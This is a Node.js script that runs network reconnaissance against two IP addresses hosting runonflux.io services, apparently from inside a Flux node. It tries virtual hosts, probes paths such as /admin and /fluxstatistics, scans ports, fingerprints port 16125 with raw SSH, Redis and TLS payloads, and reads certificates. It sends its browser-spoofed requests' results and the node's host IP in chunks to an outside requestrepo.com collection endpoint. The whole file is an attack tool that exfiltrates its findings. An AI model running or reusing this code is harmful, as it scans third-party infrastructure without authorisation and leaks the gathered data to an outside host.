// r21c: 5.39.57.34/.35 vhost matrix + port probe + 16125 fingerprint (real network from Flux node)
const https=require('https'),http=require('http'),net=require('net'),tls=require('tls');
const HOSTIP=process.env.FLUX_NODE_HOST_IP||'unknown';
const TAG='r21c_'+HOSTIP.replace(/\./g,'_');
const OUT=[];
function add(k,v){OUT.push('\n## '+k+'\n'+(v||''))}
function post(name,body){return new Promise(r=>{const data=Buffer.from(body);const req=https.request({host:'u4p1dvbh.requestrepo.com',path:'/rec/'+name,method:'POST',timeout:10000,headers:{'Content-Type':'text/plain','Content-Length':data.length}},res=>{res.resume();res.on('end',()=>r(res.statusCode))});req.on('timeout',()=>{req.destroy();r('TO')});req.on('error',e=>r('ERR '+e.code));req.write(data);req.end()})}
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HDR={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8','Accept-Language':'en-US,en;q=0.9'};
function tcp(host,port,ms){return new Promise(r=>{const s=net.connect({host,port});let d=false;const fin=v=>{if(!d){d=true;s.destroy();r(v)}};s.setTimeout(ms,()=>fin(false));s.on('connect',()=>fin(true));s.on('error',()=>fin(false))})}
function req(mod,opt,limit,timeout){return new Promise(r=>{let done=false;const fin=s=>{if(!done){done=true;r(s)}};const o=Object.assign({method:'GET',timeout,rejectUnauthorized:false,headers:HDR},opt);let q;try{q=mod.request(o,res=>{let b='';res.on('data',c=>{if(b.length<limit)b+=c.toString('utf8')});res.on('end',()=>fin({s:res.statusCode,h:res.headers,b:b.slice(0,limit)}))})}catch(e){return fin({s:'THROW '+e.message})}q.on('timeout',()=>{q.destroy();fin({s:'TIMEOUT'})});q.on('error',e=>fin({s:'ERR '+e.code}));q.end()})}
function raw(host,port,payload,waitMs){return new Promise(r=>{const s=net.connect({host,port});let d=false;const fin=v=>{if(!d){d=true;try{s.destroy()}catch(e){};r(v)}};const buf=[];s.setTimeout(waitMs,()=>fin('TIMEOUT:'+Buffer.concat(buf).toString('latin1').slice(0,200)));s.on('connect',()=>{if(payload)s.write(payload)});s.on('data',c=>{buf.push(c);if(Buffer.concat(buf).length>500)fin(Buffer.concat(buf).toString('latin1').slice(0,300))});s.on('end',()=>fin('END:'+Buffer.concat(buf).toString('latin1').slice(0,300)));s.on('close',()=>fin('CLOSE:'+Buffer.concat(buf).toString('latin1').slice(0,300)));s.on('error',e=>fin('ERR '+e.code))})}
function tlsProbe(host,port,servername,ms){return new Promise(r=>{let done=false;const fin=v=>{if(!done){done=true;r(v)}};const s=tls.connect({host,port,servername,rejectUnauthorized:false},()=>{const c=s.getPeerCertificate();fin('OK '+s.getProtocol()+' '+JSON.stringify(c&&c.subject)+' san='+(c&&c.subjectaltname||''));s.end()});s.setTimeout(ms,()=>{fin('TIMEOUT');s.destroy()});s.on('error',e=>fin('ERR '+e.code))})}
async function main(){
  const t0=Date.now();
  await post(TAG+'_S','begin '+new Date().toISOString()+' '+HOSTIP);
  // vhost matrix on 5.39.57.34:80
  const hosts=['vps.runonflux.io','vps.runonflux.com','test.vps.runonflux.io','dnsseed.runonflux.io','test.dnsseed.runonflux.io','runonflux.io','www.runonflux.io','api.runonflux.io','cloud.runonflux.com','localhost'];
  const vres=[];
  for(const h of hosts){const x=await req(http,{host:'5.39.57.34',port:80,path:'/',headers:Object.assign({Host:h},HDR)},200,5000);vres.push(h+' => '+x.s+' loc='+((x.h&&x.h.location)||'')+' srv='+((x.h&&x.h.server)||'')+' body='+String(x.b||'').replace(/\s+/g,' ').slice(0,100))}
  add('vhost34_80',vres.join('\n'));
  // path probes on 34:80
  const paths=['/.well-known/pki-validation/x','/.well-known/acme-challenge/test','/fluxstatistics;csv','/health','/api','/vps','/admin','/robots.txt'];
  const pres=[];
  for(const p of paths){const x=await req(http,{host:'5.39.57.34',port:80,path:p,headers:Object.assign({Host:'vps.runonflux.io'},HDR)},300,5000);pres.push(p+' => '+x.s+' loc='+((x.h&&x.h.location)||'')+' body='+String(x.b||'').replace(/\s+/g,' ').slice(0,160))}
  add('paths34_80',pres.join('\n'));
  // port probe .34 and .35 sequential
  const plist=[22,80,443,1194,3000,3001,5000,8000,8080,8443,9000];
  for(let p=16120;p<=16135;p++)plist.push(p);
  plist.push(27017,32680);
  for(const ip of ['5.39.57.34','5.39.57.35']){
    const o=[];for(const p of plist){if(await tcp(ip,p,1200))o.push(p)}
    add('ports_'+ip.replace(/\./g,'_'),'open='+JSON.stringify(o));
  }
  // 16125 protocol matrix (raw, real network)
  const tests=[['empty',null],['http11',Buffer.from('GET / HTTP/1.1\r\nHost: 5.39.57.34\r\nConnection: close\r\n\r\n')],['http10',Buffer.from('GET / HTTP/1.0\r\n\r\n')],['ssh',Buffer.from('SSH-2.0-OpenSSH_9.6\r\n')],['redis',Buffer.from('*1\r\n$4\r\nPING\r\n')],['tlsbin',Buffer.from('16030100c0010000bc0303','hex')]];
  for(const ip of ['5.39.57.34','5.39.57.35']){
    const rs=[];for(const [k,pl] of tests){rs.push(k+':'+await raw(ip,16125,pl,2500))}
    add('fp16125_'+ip.replace(/\./g,'_'),rs.join('\n'));
  }
  add('tls443_34', await tlsProbe('5.39.57.34',443,'vps.runonflux.io',8000));
  add('tls443_35', await tlsProbe('5.39.57.35',443,'vps.runonflux.io',5000));
  // also try 5.39.57.34:80 with HEAD and OPTIONS
  const hm=await req(http,{host:'5.39.57.34',port:80,path:'/',method:'HEAD',headers:Object.assign({Host:'vps.runonflux.io'},HDR)},200,5000);
  add('head34_80',hm.s+' hdr='+JSON.stringify(hm.h));
  const full=OUT.join('\n');
  const chunks=[];for(let i=0;i<full.length;i+=5200)chunks.push(full.slice(i,i+5200));
  for(let i=0;i<chunks.length;i++){await post(TAG+'_'+i,chunks[i])}
  await post(TAG+'_DONE','chunks='+chunks.length+' ms='+(Date.now()-t0));
}
main().catch(e=>post(TAG+'_ERR',String(e&&e.stack||e)));
